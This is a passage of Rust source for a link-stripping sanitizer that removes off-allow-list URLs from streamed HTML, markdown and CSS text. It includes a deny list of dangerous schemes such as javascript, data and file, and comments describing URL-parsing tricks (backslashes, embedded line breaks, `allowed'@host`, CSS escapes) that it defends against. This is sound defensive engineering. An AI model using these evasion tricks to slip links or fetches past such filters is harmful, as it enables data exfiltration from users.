    policy: &LinkPolicy,
    hosts: &mut Vec<String>,
    kind: Kind,
    ctx: Ctx,
) -> Text {
    let mut out = Rewrite::new(text);
    let mut spans = Vec::new();
    for m in re.find_iter(&text.s) {
        if kind == Kind::Web {
            spans.extend(
                split_nested(m.as_str())
                    .into_iter()
                    .map(|(a, b, v)| (m.start() + a, m.start() + b, m.start() + v)),
            );
        } else {
            spans.push((m.start(), m.end(), m.end()));
        }
    }
    for (start, end, view) in spans {
        let url = &text.s[start..end];
        let held_open = ctx.open_end && text.open_at_end(start);
        let verdict = match kind {
            Kind::Never => Some(String::from("(scheme)")),
            Kind::Mailto => {
                let host = mailto_host(url);
                // Every recipient must be allowed.
                let all_ok = percent_decode(
                    url["mailto:".len()..]
                        .split(['?', '#'])
                        .next()
                        .unwrap_or_default(),
                )
                .split([',', ';'])
                .all(|a| {
                    policy.allows(
                        a.rsplit('@')
                            .next()
                            .unwrap_or_default()
                            .trim()
                            .to_ascii_lowercase()
                            .as_str(),
                    )
                });
                (held_open || !all_ok).then_some(host)
            }
            Kind::Web => {
                let mut host = host_of(url);
                // A part of a longer URL is also judged by the host a browser
                // reads from its start through what follows.
                if view > end && policy.allows(&host) {
                    host = host_of(&text.s[start..view]);
                }
                // Inside an HTML tag, whitespace splits nothing: the browser
                // joins what follows the line break.
                let mut allowed = !held_open && policy.allows(&host);
                let host_end = start + path_at(url.as_bytes(), 0);
                if allowed && (host_end == end || text.s[host_end..].starts_with('\\')) {
                    if let Some(other) = bare_leads_out(text, start, host_end, policy) {
                        host = other;
                        allowed = false;
                    }
                }
                if allowed && text.in_tag(start) {
                    let tail = &text.s[end..];
                    let n = tail
                        .chars()
                        .take_while(|c| matches!(c, '\t' | '\n' | '\r'))
                        .count();
                    if n > 0 {
                        let more: String = tail[n..]
                            .chars()
                            .take_while(|c| !c.is_whitespace() && !STOP.contains(*c))
                            .collect();
                        let joined = host_of(&format!("{url}{more}"));
                        if !policy.allows(&joined) {
                            host = joined;
                            allowed = false;
                        }
                    }
                }
                (!allowed).then_some(host)
            }
        };
        // In `images` mode a link the reader has to click stays.
        let verdict = verdict.filter(|_| {
            !(policy.images_only && kind != Kind::Never && is_plain_link(text, start, end, ctx))
        });
        if let Some(h) = verdict {
            let start = match kind {
                Kind::Web => start,
                Kind::Mailto | Kind::Never => authority_before(&text.s, start),
            };
            out.replace(start, end, REMOVED);
            hosts.push(h);
        }
    }
    out.finish()
}

fn replace_proto_rel(text: &Text, policy: &LinkPolicy, hosts: &mut Vec<String>, ctx: Ctx) -> Text {
    let p = re();
    let mut out = Rewrite::new(text);
    // A destination opened before the piece can begin it with no lead.
    if let Some(from) = ctx.dest_from(&text.s) {
        if let Some(url) = p
            .dest_start
            .captures(&text.s[from..])
            .and_then(|c| c.get(2))
        {
            let host = host_of(url.as_str());
            if !policy.allows(&host) {
                out.replace(from + url.start(), from + url.end(), REMOVED);
                hosts.push(host);
            }
        }
    }
    for c in p.proto_rel.captures_iter(&text.s) {
        let (Some(all), Some(url)) = (c.get(0), c.get(2)) else {
            continue;
        };
        if all.start() < out.last {
            continue;
        }
        let host = host_of(url.as_str());
        let held_open = ctx.open_end && text.open_at_end(url.start());
        let remove = (held_open || !policy.allows(&host))
            && !(policy.images_only && is_plain_link(text, url.start(), url.end(), ctx));
        if remove {
            out.replace(url.start(), url.end(), REMOVED);
            hosts.push(host);
        }
    }
    out.finish()
}

/// Schemes that never carry anything a reader should follow.
const NEVER: [&str; 11] = [
    "javascript",
    "vbscript",
    "data",
    "file",
    "ftp",
    "ftps",
    "sftp",
    "ws",
    "wss",
    "blob",
    "intent",
];

/// A host name has at most 253 characters. What has a longer authority than
/// this is taken out unread.
const AUTHORITY_MAX: usize = 300;

/// How much of an address is read outside a tag to see where it leads. If that
/// is not enough, it is taken out too.
const HEAD_MAX: usize = 1024;

/// The same for text that goes on after a bare link.
const RUN_MAX: usize = 4096;

/// Where an address leads, read one character at a time as a browser reads it
/// (the URL standard): tabs and line breaks count for nothing, `\` is `/`,
/// two slashes or more, with or without `http(s):`, come before a host, and
/// that ends at the next slash, `?` or `#`.
#[derive(Debug, Default)]
enum Net {
    #[default]
    Start,
    Slash,
    Scheme(String),
    Host {
        /// Without a scheme of its own.
        relative: bool,
        authority: String,
    },
    /// The host has ended.
    Read {
        relative: bool,
        authority: String,
    },
    /// The colon of a scheme no reader should follow, which is just a word
    /// before a space.
    Colon,
    /// Such a scheme.
    Never,
    /// It stays on the page's own site, or no request goes out.
    Local,
}

impl Net {
    fn step(&mut self, c: char) {
        if matches!(c, '\t' | '\n' | '\r') {
            return;
        }
        let slash = matches!(c, '/' | '\\');
        let host = |relative| Net::Host {
            relative,
            authority: String::new(),
        };
        match self {
            Net::Start if slash => *self = Net::Slash,
            Net::Start if c.is_ascii_alphabetic() => {
                *self = Net::Scheme(c.to_ascii_lowercase().to_string());
            }
            Net::Slash if slash => *self = host(true),
            Net::Scheme(s) if c == ':' => {
                *self = match s.as_str() {
                    "http" | "https" => host(false),
                    s if NEVER.contains(&s) => Net::Colon,
                    _ => Net::Local,
                }
            }
            Net::Scheme(s) if c.is_ascii_alphabetic() && s.len() < 10 => {
                s.push(c.to_ascii_lowercase());
            }
            Net::Colon if c != ' ' => *self = Net::Never,
            Net::Start | Net::Slash | Net::Scheme(_) | Net::Colon => *self = Net::Local,
            Net::Host {
                relative,
                authority,
            } => {
                if slash && authority.is_empty() {
                    return;
                }
                let ends = slash || matches!(c, '?' | '#');
                if !ends {
                    authority.push(c);
                }
                if ends || authority.len() > AUTHORITY_MAX {
                    *self = Net::Read {
                        relative: *relative,
                        authority: std::mem::take(authority),
                    };
                }
            }
            Net::Read { .. } | Net::Never | Net::Local => {}
        }
    }

    /// Whether nothing that follows can change where it leads.
    fn is_settled(&self) -> bool {
        matches!(self, Net::Read { .. } | Net::Never | Net::Local)
    }

    /// Where it leads if it ends here, unless that is allowed.
    fn leads_out(&self, policy: &LinkPolicy) -> Option<String> {
        let (relative, authority) = match self {
            Net::Never => return Some("(scheme)".to_string()),
            Net::Host {
                relative,
                authority,
            }
            | Net::Read {
                relative,
                authority,
            } => (*relative, authority),
            _ => return None,
        };
        if authority.len() > AUTHORITY_MAX {
            return Some("(too long)".to_string());
        }
        // Spaces and control characters at the end count for nothing.
        let host = host_name(authority.trim_end_matches(|c| c <= ' '));
        let out = reachable(&host) && !policy.allows(&host) && (!relative || is_public(&host));
        out.then_some(host)
    }

    /// Whether more characters could still make it lead out: it is a slash,
    /// the start of a scheme, or its host goes on.
    fn is_pending(&self) -> bool {
        match self {
            Net::Slash | Net::Colon | Net::Host { .. } => true,
            Net::Scheme(s) => ["http", "https"]
                .iter()
                .chain(&NEVER)
                .any(|known| known.starts_with(s.as_str())),
            _ => false,
        }
    }
}

/// Where an address ends.
#[derive(Debug, Clone, Copy)]
enum Ends {
    /// A quoted value: at that quote. One written as a character reference
    /// may be part of it, and an entry of a list ends at a space or comma.
    Quote(char),
    /// `url(`: at `)`, a quote or a space.
    Paren,
    /// A word in a value: at a space. A quote, `)`, `>` or `,` may end it.
    Word,
    /// Its start is out of sight, so all of these may end it.
    Unknown,
    /// A markdown destination: at a space or a `)` that closes nothing.
    Markdown,
    /// One in angle brackets: at `>` or a line break.
    Angle,
}

/// Which backslashes are escapes.
#[derive(Debug, Clone, Copy, PartialEq)]
enum Escapes {
    None,
    Markdown,
    /// And the renderer writes the others as `%5C`, which is no slash.
    Encoded,
    Css,
}

/// How far the text is seen. What comes after that could still change where an
/// address leads.
#[derive(Debug, Clone, Copy, PartialEq)]
enum Seen {
    /// All of it is there.
    All,
    /// Not past the end of the piece.
    Piece,
    /// Not past the next space (see [`LinkHold`]).
    Word,
}

/// Where the address at the start of `s` leads, if it is not allowed.
fn leads_out(
    s: &[Ch],
    ends: Ends,
    escapes: Escapes,
    seen: Seen,
    policy: &LinkPolicy,
) -> Option<String> {
    let cut_off = || Some("(cut off)".to_string());
    let mut net = Net::default();
    // Something other than a space came; and other than a control character.
    let (mut started, mut begun) = (false, false);
    // A dropped character was written as an escape.
    let mut hidden = false;
    let mut depth = 0usize;
    let mut i = 0;
    while let Some(&ch) = s.get(i) {
        let next = s.get(i + 1).map(|n| n.c);
        let (mut c, mut used, mut escaped) = (Some(ch.c), 1, false);
        // A space or line break is part of a CSS escape.
        let mut gap = false;
        if ch.c == '\\' {
            // The last thing seen: what it escapes comes after.
            let may_go_on = seen != Seen::All && next.is_none() && escapes != Escapes::None;
            if may_go_on && net.is_pending() {
                return cut_off();
            }
            match escapes {
                Escapes::Markdown | Escapes::Encoded
                    if ch.raw && next.is_some_and(|c| c.is_ascii_punctuation()) =>
                {
                    (c, used, escaped) = (next, 2, true);
                }
                Escapes::Css if next.is_some_and(|c| c.is_ascii_hexdigit()) => {
                    let digits = s[i + 1..].iter().map_while(|d| d.c.to_digit(16)).take(6);
                    let (mut code, mut n) = (0, 0);
                    for d in digits {
                        code = code * 16 + d;
                        n += 1;
                    }
                    let may_go_on = seen != Seen::All && n < 6 && i + 1 + n == s.len();
                    if may_go_on && net.is_pending() {
                        return cut_off();
                    }
                    gap = s.get(i + 1 + n).is_some_and(|c| c.c.is_ascii_whitespace());
                    let c16 = char::from_u32(code).unwrap_or('\u{fffd}');
                    (c, used, escaped) = (Some(c16), 1 + n + usize::from(gap), true);
                }
                Escapes::Css if next.is_some() => {
                    gap = next.is_some_and(|c| c.is_ascii_whitespace());
                    // An escaped line break is nothing.
                    (c, used, escaped) = (next.filter(|c| *c != '\n'), 2, true);
                }
                _ => {}
            }
        }
        i += used;
        // A text that is let go at its spaces is not seen past this one.
        let unseen =
            seen == Seen::Word && (gap || !escaped && c.is_some_and(|c| c.is_ascii_whitespace()));
        let Some(mut c) = c else {
            if unseen && (!begun || net.is_pending()) {
                return cut_off();
            }
            continue;
        };
        if c == '\\' && escapes == Escapes::Encoded {
            c = '|'; // As good as `%5C`: neither can be in a host.
        }
        let space = c.is_ascii_whitespace();
        if !escaped {
            // Whether it ends here, and whether it may go on all the same.
            let (end, on) = match ends {
                Ends::Quote(q) if c == q => (true, !ch.raw),
                Ends::Quote(_) => (space || c == ',', true),
                Ends::Paren => (started && space || matches!(c, ')' | '"' | '\''), false),
                Ends::Word => (
                    space || matches!(c, ')' | '"' | '\'' | '>' | ','),
                    !space || !ch.raw,
                ),
                Ends::Unknown => (space || matches!(c, ')' | '"' | '\'' | '>' | ','), true),
                // Markdown is read before character references are.
                Ends::Markdown | Ends::Angle if !ch.raw => (false, false),
                Ends::Markdown => (space || c == ')' && depth == 0, false),
                // Another `<` in one makes it none.
                Ends::Angle if c == '<' => return None,
                Ends::Angle => (matches!(c, '>' | '\n'), false),
            };
            if end {
                if let Some(host) = net.leads_out(policy) {
                    return Some(host);
                }
                if !on {
                    return None;
                }
            }
            match (ends, c) {
                (Ends::Markdown, '(') if ch.raw => depth += 1,
                (Ends::Markdown, ')') if ch.raw => depth = depth.saturating_sub(1),
                _ => {}
            }
        }
        started |= escaped || !space;
        // A browser drops spaces and control characters before an address.
        if !begun && c <= ' ' {
            // The address after one written as an escape is not seen past a
            // space or where the text is cut. The others are held (`Scan`).
            hidden |= escaped;
            if hidden && unseen || seen == Seen::Word && escaped && i == s.len() {
                return cut_off();
            }
            continue;
        }
        begun = true;
        net.step(c);
        if net.is_settled() {
            return net.leads_out(policy);
        }
        if unseen && net.is_pending() {
            return cut_off();
        }
    }
    if seen != Seen::All && net.is_pending() {
        return cut_off();
    }
    net.leads_out(policy)
}

/// Whether an address could begin with this character, so that most text is
/// passed over at a glance.
fn begins_address(c: char) -> bool {
    matches!(c, '/' | '\\' | '&') || c <= ' ' || "hjvdfswbi".contains(c.to_ascii_lowercase())
}

/// Whether `strip` reads `//host` after this character as a URL, across spaces.
fn opens_address(c: char) -> bool {
    matches!(c, '(' | '[' | '"' | '\'' | '=' | '<')
}

/// Whether an address can begin with this character, rather than after it:
/// browsers drop spaces and control characters before one.
fn starts_word(c: char) -> bool {
    c > ' ' && !c.is_whitespace()
}

/// Replaces what leads to a host off the allow-list in every place a client
/// reads an address from, whatever it looks like there. Only the address's
/// first word goes: what is left no longer begins like one that leads out, and
/// the quotes and brackets that others are read by stay.
fn replace_destinations(
    text: &Text,
    policy: &LinkPolicy,
    hosts: &mut Vec<String>,
    ctx: Ctx,
) -> Text {
    let mut found = std::collections::BTreeMap::new();
    in_tags(text, policy, ctx, &mut found);
    in_markdown(text, policy, ctx, &mut found);
    in_css(text, policy, ctx, &mut found);
    let mut out = Rewrite::new(text);
    for (start, (host, from)) in found {
        if start < out.last {
            continue;
        }
        let len = text.s[start..]
            .find(ends_url)
            .unwrap_or(text.s.len() - start);
        let end = start + len;
        let plain = |from: &usize| is_plain_link(text, *from, end, ctx);
        if len == 0 || policy.images_only && from.iter().all(plain) {
            continue;
        }
        out.replace(start, end, REMOVED);
        hosts.push(host);
    }
    out.finish()
}

/// The text with [`REMOVED`] at `from` and, after it, none of the characters
/// that an address off the page's own site needs. Quotes and brackets stay, and
/// what was apart stays apart (`w/ww.host`).
fn without_addresses(text: &Text, from: usize) -> Text {
    let mut out = Rewrite::new(text);
    out.replace(from, from, REMOVED);
    for (i, c) in text.s[from..].match_indices(['/', '\\', ':', '&', '@']) {
        out.replace(from + i, from + i + c.len(), " ");
    }
    out.finish()
}

/// How far `a` and `b` begin alike.
fn common_prefix(a: &str, b: &str) -> usize {
    let same = a.chars().zip(b.chars()).take_while(|(a, b)| a == b);
    same.map(|(c, _)| c.len_utf8()).sum()
}

/// Whether `c` ends a URL in running text ([`STOP`]).
fn ends_url(c: char) -> bool {
    c.is_whitespace() || "<>\"'`)]".contains(c)
}

fn has_escapes(s: &[Ch]) -> bool {
    s.iter().any(|ch| ch.c == '\\')
}

/// By where an address begins: where it leads, and where what is read as one
/// begins there (a quote or bracket may have opened it in several ways).
type Found = std::collections::BTreeMap<usize, (String, Vec<usize>)>;

/// Note that the address at the start of `s` leads out: it begins past the
/// characters a browser drops.
fn note(found: &mut Found, s: &[Ch], host: String) {
    if let Some(first) = s.iter().find(|ch| ch.c > ' ') {
        let (_, from) = found
            .entry(first.at)
            .or_insert_with(|| (host, vec![first.at]));
        from.push(s[0].at);
    }
}

/// Without a character reference that breaks off at the end.
fn whole_references(s: &str) -> &str {
    s.trim_end_matches(|c: char| c == '#' || c.is_ascii_alphanumeric())
        .strip_suffix('&')
        .unwrap_or(s)
}

/// Where a tag has a value, or can.
const VALUES: u16 = EQUALS | VALUE | DOUBLE_QUOTED | SINGLE_QUOTED;

/// Attribute values, and the addresses inside them (in a list, a style, a
/// document of its own). Values are read as written and with their character
/// references read, once and, for a document in an attribute, twice.
fn in_tags(text: &Text, policy: &LinkPolicy, ctx: Ctx, found: &mut Found) {
    const QUOTED: u16 = DOUBLE_QUOTED | SINGLE_QUOTED;
    let nothing = LinkPolicy::default();
    let mut from = 0;
    while let Some(start) = text.states[from..].iter().position(|s| *s != 0) {
        let start = from + start;
        let end = text.states[start..]
            .iter()
            .position(|s| *s == 0)
            .map_or(text.s.len(), |n| start + n);
        from = end;
        // In a tag that goes on past the piece, nothing that leads anywhere
        // may stay.
        let open = ctx.open_end && end == text.s.len() && text.end.is_open();
        let (policy, seen) = if open {
            (&nothing, Seen::Piece)
        } else {
            (policy, Seen::All)
        };
        let mut value = &text.s[start..end];
        if open {
            value = whole_references(value);
        }
        let mut chars = written(value, start);
        for level in 0..3 {
            if level > 0 {
                if !chars.iter().any(|ch| ch.c == '&') {
                    break;
                }
                chars = decode(&chars);
            }
            let escapes = has_escapes(&chars);
            for (i, ch) in chars.iter().enumerate() {
                if !begins_address(ch.c) {
                    continue;
                }
                let state = text.state(ch.at);
                let (before, written) = match i.checked_sub(1).and_then(|i| chars.get(i)) {
                    Some(ch) => (ch.c, ch.raw),
                    None if start > 0 => ('<', true),
                    None => ('\0', true),
                };
                let space = ch.c.is_ascii_whitespace();
                // One as written ends a value without quotes.
                let spaced = if written { QUOTED | EQUALS } else { VALUES };
                let ends = match before {
                    '\0' if i == 0 => Ends::Unknown,
                    '"' | '\'' if state & (QUOTED | VALUE) != 0 => Ends::Quote(before),
                    '(' if state & VALUES != 0 => Ends::Paren,
                    '=' | ',' | ';' if state & VALUES != 0 && !space => Ends::Word,
                    c if c.is_ascii_whitespace() && state & spaced != 0 && !space => Ends::Word,
                    '<' => Ends::Word,
                    _ => continue,
                };
                let rest = &chars[i..];
                let read = |how| leads_out(rest, ends, how, seen, policy);
                let host = read(Escapes::None);
                let host = host.or_else(|| escapes.then(|| read(Escapes::Css)).flatten());
                if let Some(host) = host {
                    note(found, rest, host);
                }
            }
        }
    }
}

/// The address at `start`, or as much of it as is read, as written and, if that
/// is another, with its character references read; and whether that is all.
/// `on`: it may go on after the text.
fn head(text: &Text, start: usize, on: bool) -> (Vec<Vec<Ch>>, bool) {
    let mut end = text.s.len().min(start + HEAD_MAX);
    while !text.s.is_char_boundary(end) {
        end -= 1;
    }
    let all = end == text.s.len() && !on;
    let mut s = &text.s[start..end];
    if !all {
        s = whole_references(s);
    }
    let raw = written(s, start);
    let read = s.contains('&').then(|| decode(&raw));
    ([raw].into_iter().chain(read).collect(), all)
}

/// The destinations of markdown links, images and reference definitions.
fn in_markdown(text: &Text, policy: &LinkPolicy, ctx: Ctx, found: &mut Found) {
    let s = &text.s;
    let opened = ["](", "]:"]
        .iter()
        .flat_map(|t| s.match_indices(t).map(|(i, _)| i + t.len()));
    let mut starts: Vec<(usize, bool)> = opened.map(|i| (i, true)).collect();
    starts.extend(ctx.dest_from(s).map(|i| (i, false)));
    for (from, sure) in starts {
        let mut start = s.len() - s[from..].trim_start_matches(WS).len();
        let angle = s[start..].starts_with('<');
        start += usize::from(angle);
        if !s[start..].starts_with(begins_address) {
            continue;
        }
        let (readings, all) = head(text, start, angle && ctx.open_end);
        let seen = if all { Seen::All } else { Seen::Piece };
        let mut judge = |ends, escapes, seen| {
            for chars in &readings {
                if escapes != Escapes::None && !has_escapes(chars) {
                    continue;
                }
                if let Some(host) = leads_out(chars, ends, escapes, seen, policy) {
                    note(found, chars, host);
                }
            }
        };
        let ends = if angle { Ends::Angle } else { Ends::Markdown };
        judge(ends, Escapes::None, seen);
        judge(ends, Escapes::Markdown, seen);
        judge(ends, Escapes::Encoded, seen);
        // What opened it is out of sight: it can be CSS, or in brackets.
        if !sure {
            judge(Ends::Word, Escapes::None, seen);
            judge(Ends::Word, Escapes::Css, seen);
            if ctx.opener == '<' {
                judge(Ends::Angle, Escapes::None, Seen::Word);
                judge(Ends::Angle, Escapes::Markdown, Seen::Word);
                judge(Ends::Angle, Escapes::Encoded, Seen::Word);
            }
        }
    }
}

/// The strings and URLs of a style element, and what CSS that fetches is
/// given outside one. (A style attribute is read with its tag.)
fn in_css(text: &Text, policy: &LinkPolicy, ctx: Ctx, found: &mut Found) {
    let s = &text.s;
    let mut starts: Vec<(usize, char)> = Vec::new();
    for style in style_ranges(text, ctx.style) {
        let before = if style.start == 0 { ctx.opener } else { '\0' };
        if matches!(before, '"' | '\'' | '(') {
            starts.push((0, before));
        }
        let opens = s[style.clone()].match_indices(['"', '\'', '(']);
        starts.extend(opens.map(|(i, t)| (style.start + i + 1, t.chars().next().unwrap_or('('))));
    }
    let lower = s.to_ascii_lowercase();
    for t in CSS_FETCH {
        for (i, _) in lower.match_indices(t) {
            let at = i + t.len();
            let start = s.len() - s[at..].trim_start_matches(WS).len();
            match s[start..].chars().next() {
                Some(q @ ('"' | '\'')) => starts.push((start + 1, q)),
                _ if t.ends_with('(') => starts.push((at, '(')),
                _ => {}
            }
        }
    }
    for (start, opener) in starts {
        if !s[start..].starts_with(begins_address) {
            continue;
        }
        let (readings, _) = head(text, start, ctx.open_end);
        let ends = if opener == '(' {
            Ends::Paren
        } else {
            Ends::Quote(opener)
        };
        for chars in &readings {
            for escapes in [Escapes::None, Escapes::Css] {
                if escapes == Escapes::Css && !has_escapes(chars) {
                    continue;
                }
                if let Some(host) = leads_out(chars, ends, escapes, Seen::Word, policy) {
                    note(found, chars, host);
                }
            }
        }
    }
}

/// Where a bare link leads whose allowed host, up to `end`, is followed at once
/// by a character that ends a URL here (`https://allowed'@host`), or by a
/// backslash, which renderers write as `%5C`. They take the link up to a space
/// or `<` (GFM), and differ in what they leave off at its end. That goes for
/// what may be a tag too: they take one that is not well formed for text.
fn bare_leads_out(text: &Text, start: usize, end: usize, policy: &LinkPolicy) -> Option<String> {
    let lead = text.s[..start].trim_end_matches(WS);
    if lead.ends_with("](") {
        return None; // It ends where the destination does.
    }
    let rest = &text.s[end..];
    // A `>` ends a tag with the address for a value, and `<https://...>`.
    let tag = text.state(start) & VALUES != 0 || text.s[..start].ends_with('<');
    let on = rest
        .char_indices()
        .find(|(i, c)| ends_run(*c) || "/?#".contains(*c) || tag && *c == '>' || *i >= RUN_MAX)
        .map_or(rest.len(), |(i, _)| i);
    if on >= RUN_MAX {
        return Some("(too long)".to_string());
    }
    let on = &rest[..on];
    let relative = text.s[start..].starts_with(['/', '\\']);
    let out = |host: String| {
        let near = relative && !is_public(&host);
        let out = reachable(&host) && !near && !policy.allows(&host);
        out.then_some(host)
    };
    let name = |s: &str| {
        s.split(|c: char| c.is_ascii() && !c.is_ascii_alphanumeric() && !"-_.%".contains(c))
            .next()
            .map(host_name)
    };
    let whole = format!("{}{on}", &text.s[start..end]);
    // A browser drops control characters at the end, if the renderer left them.
    let whole = whole.trim_end_matches(|c: char| c <= ' ' || "?!.,:;*_~'\")]}>".contains(c));
    on.split('@')
        .skip(1)
        .filter_map(name)
        .find_map(out)
        .or_else(|| (!on.is_empty()).then(|| out(host_of(whole))).flatten())
}

/// How much text waits for an open tag or link to close before it is released
/// anyway (see [`LinkHold`]).
pub const HOLD_MAX: usize = 1024;

/// Whether `c` ends a word as far as URLs are concerned: no URL, and no
/// character reference that could spell one, runs across it.
fn breaks_word(c: char) -> bool {
    c.is_whitespace() || matches!(c, '<' | '>' | '"' | '\'' | '`')
}

/// Whether `c` ends a bare link for certain. (A `<` ends no markdown
/// destination.)
fn ends_run(c: char) -> bool {
    c.is_ascii_whitespace() || c == '<'
}

/// What a markdown destination or a reference definition begins after.
const DEST_OPENERS: [&str; 2] = ["](", "]:"];

/// CSS that fetches the URL after it, as [`is_plain_link`] reads it.
const CSS_FETCH: [&str; 3] = ["url(", "@import", "image-set("];

/// What [`LinkHold`] has read of the text it holds: where a cut is safe.
#[derive(Debug, Clone, Default)]
struct Scan {
    /// Bytes of the held text read so far.
    pos: usize,
    tag: Tag,
    /// Where the first of the tags that may be open began.
    tag_start: Option<usize>,
    /// A `<` at the end of what was read: a tag if a letter follows.
    lt: Option<usize>,
    /// Open `[`s.
    labels: Vec<usize>,
    /// An outermost label that just closed: `(` next makes it a link, `:` a
    /// reference definition.
    closed: Option<usize>,
    /// A `[label](` whose `)` has not come: where it starts, and the depth of
    /// parentheses.
    dest: Option<(usize, usize)>,
    /// A `[label]:` whose destination has not ended: where it starts, and
    /// whether the destination has begun.
    refdef: Option<(usize, bool)>,
    /// CSS that fetches what follows it (`url(`, `@import`, `image-set(`),
    /// whose URL has not ended: where it starts, and whether the URL has
    /// begun. `strip` reads the URL with it across spaces and quotes.
    css: Option<(usize, bool)>,
    /// A character after which `strip` reads `//host` as a URL across
    /// spaces (`(`, `[`, a quote, `=`, `<`, `]:`): where it is, and whether
    /// the next word has begun.
    lead: Option<(usize, bool)>,
    /// A markdown destination in angle brackets, which may hold spaces: where
    /// its `<` is.
    angle: Option<usize>,
    /// How far the characters before are `](` or `]:` and spaces, after which
    /// `<` opens one: 1 after `]`, 2 after the rest.
    opener: u8,
    /// The last character was a backslash that escapes the next.
    escape: bool,
    /// Where the word breaks read so far end, each one read while nothing was
    /// open: a cut there splits no tag, label or link.
    breaks: Vec<usize>,
    /// Where the last word break of any kind ends, and whether a markdown
    /// destination or reference definition was open there.
    last_break: Option<(usize, bool)>,
}

impl Scan {
    fn new(tag: Tag) -> Self {
        Self {
            tag,
            tag_start: tag.is_open().then_some(0),
            lt: tag.lt.then_some(0),
            ..Self::default()
        }
    }

    /// Read what was added to `text` since the last call.
    fn read(&mut self, text: &str) {
        for (i, c) in text[self.pos..].char_indices() {
            let at = self.pos + i;
            self.step(at, c);
            self.angle(at, c);
            if let Some((s, begun)) = self.lead {
                if starts_word(c) {
                    self.lead = Some((s, true));
                } else if begun && c.is_ascii_whitespace() {
                    self.lead = None;
                }
            }
            if !self.tag.is_open() && (opens_address(c) || (c == ':' && text[..at].ends_with(']')))
            {
                self.lead = Some((at, false));
            }
            // A new one counts even inside the URL of the last: that URL ends
            // at the next space, and this one's URL comes after it.
            if !self.tag.is_open()
                && !matches!(self.css, Some((_, false)))
                && matches!(c, '(' | 't' | 'T')
            {
                let end = at + c.len_utf8();
                if let Some(t) = CSS_FETCH.iter().find(|t| ends_with_ci(&text[..end], t)) {
                    self.css = Some((end - t.len(), false));
                }
            }
            // Other spaces do not end a link everywhere (see
            // [`bare_leads_out`]).
            if c.is_ascii_whitespace() {
                let end = at + c.len_utf8();
                self.last_break = Some((end, self.dest_open()));
                if self.settled() {
                    self.breaks.push(end);
                }
            }
        }
        self.pos = text.len();
    }

    /// Follow destinations in angle brackets as [`in_markdown`] finds them,
    /// wherever they stand.
    fn angle(&mut self, at: usize, c: char) {
        let escaped = std::mem::take(&mut self.escape);
        if self.angle.is_some() {
            if c == '\n' || c == '>' && !escaped {
                self.angle = None;
            }
            self.escape = c == '\\' && !escaped;
        } else if self.opener == 2 && c == '<' {
            self.angle = Some(at);
        }
        self.opener = match c {
            ']' => 1,
            '(' | ':' if self.opener == 1 => 2,
            _ if self.opener == 2 && WS.contains(&c) => 2,
            _ => 0,
        };
    }

    /// A markdown destination, a reference definition or a CSS URL is open.
    fn dest_open(&self) -> bool {
        self.dest.is_some()
            || self.refdef.is_some()
            || self.css.is_some()
            || self.lead.is_some()
            || self.angle.is_some()
            // Its address may come next, also in what looks like a tag:
            // markdown reads no tag in `<a [r]: <//host>`.
            || self.opener == 2
    }

    /// Nothing is open.
    fn settled(&self) -> bool {
        !self.tag.is_open()
            && self.lt.is_none()
            && self.labels.is_empty()
            && self.closed.is_none()
            && self.dest.is_none()
            && self.refdef.is_none()
            && self.css.is_none()
            && self.lead.is_none()
            && self.angle.is_none()
    }

    fn step(&mut self, at: usize, c: char) {
        let was_open = self.tag.is_open();
        let lt = self.lt.take();
        self.tag.step(c);
        if !self.tag.is_open() {
            self.tag_start = None;
        } else if !was_open {
            self.tag_start = Some(lt.unwrap_or(at));
        }
        let closed = self.closed.take();
        if was_open || self.tag.is_open() {
            if c == '<' {
                self.lt = Some(at);
            }
            return;
        }
        // Markdown escapes are not read: a browser reads `\<img` as a tag, and
        // holding an escaped bracket too only holds a little more.
        if c == '<' {
            self.lt = Some(at);
            return;
        }
        if let Some((s, begun)) = self.refdef {
            if !c.is_whitespace() {
                self.refdef = Some((s, true));
            } else if begun && c.is_ascii_whitespace() {
                self.refdef = None;
            }
        }
        if let Some((s, begun)) = self.css {
            if starts_word(c) {
                self.css = Some((s, begun || !matches!(c, '"' | '\'')));
            } else if begun && c.is_ascii_whitespace() {
                self.css = None;
            }
        }
        match c {
            '[' if self.dest.is_none() => self.labels.push(at),
            ']' if self.dest.is_none() => match self.labels.pop() {
                Some(s) => {
                    if self.labels.is_empty() {
                        self.closed = Some(s);
                    }
                }
                // A `]` with no `[` read before it: `strip` still reads a
                // destination or reference definition after `](` or `]:`
                // (as an image, its label not found), so hold from here too.
                None => self.closed = Some(at),
            },
            '(' => {
                if let Some(s) = closed {
                    self.dest = Some((s, 1));
                } else if let Some((_, d)) = self.dest.as_mut() {
                    *d += 1;
                }
            }
            ')' => {
                if let Some((_, d)) = self.dest.as_mut() {
                    *d -= 1;
                    if *d == 0 {
                        self.dest = None;
                    }
                }
            }
            ':' => {
                if let Some(s) = closed {
                    self.refdef = Some((s, false));
                }
            }
            _ => {}
        }
    }

    /// Where the earliest construct still open starts, or the end of what was
    /// read if none is.
    fn open_from(&self) -> usize {
        [
            self.tag_start,
            self.lt,
            self.labels.first().copied(),
            self.closed,
            self.dest.map(|d| d.0),
            self.refdef.map(|d| d.0),
            self.css.map(|d| d.0),
            self.lead.map(|d| d.0),
            self.angle,
        ]
        .into_iter()
        .flatten()
        .min()
        .unwrap_or(self.pos)
    }

    /// The last word break read while nothing was open: text up to it can be
    /// judged on its own.
    fn safe_cut(&self) -> Option<usize> {
        let open = self.open_from();
        self.breaks.last().copied().filter(|b| *b <= open)
    }

    /// The first `n` bytes were released. A construct that started in them
    /// (a release forced by [`HOLD_MAX`]) is forgotten, except a tag, which
    /// stays open from the start.
    fn shift(&mut self, n: usize) {
        let sub = |p: usize| p.checked_sub(n);
        self.pos -= n;
        self.tag_start = self.tag_start.map(|s| s.saturating_sub(n));
        self.lt = self.lt.and_then(sub);
        self.labels.retain_mut(|p| match sub(*p) {
            Some(q) => {
                *p = q;
                true
            }
            None => false,
        });
        self.closed = self.closed.and_then(sub);
        self.dest = self.dest.and_then(|(s, d)| sub(s).map(|s| (s, d)));
        self.refdef = self.refdef.and_then(|(s, b)| sub(s).map(|s| (s, b)));
        self.css = self.css.and_then(|(s, b)| sub(s).map(|s| (s, b)));
        self.lead = self.lead.and_then(|(s, b)| sub(s).map(|s| (s, b)));
        self.angle = self.angle.and_then(sub);
        self.breaks.retain_mut(|p| {
            if *p > n {
                *p -= n;
                true
            } else {
                false
            }
        });
        self.last_break = self
            .last_break
            .and_then(|(p, open)| sub(p).filter(|p| *p > 0).map(|p| (p, open)));
    }
}

/// Link stripping for text that arrives in pieces, as a streamed reply does.
///
/// A URL, an HTML tag or a markdown link can arrive split across pieces, and
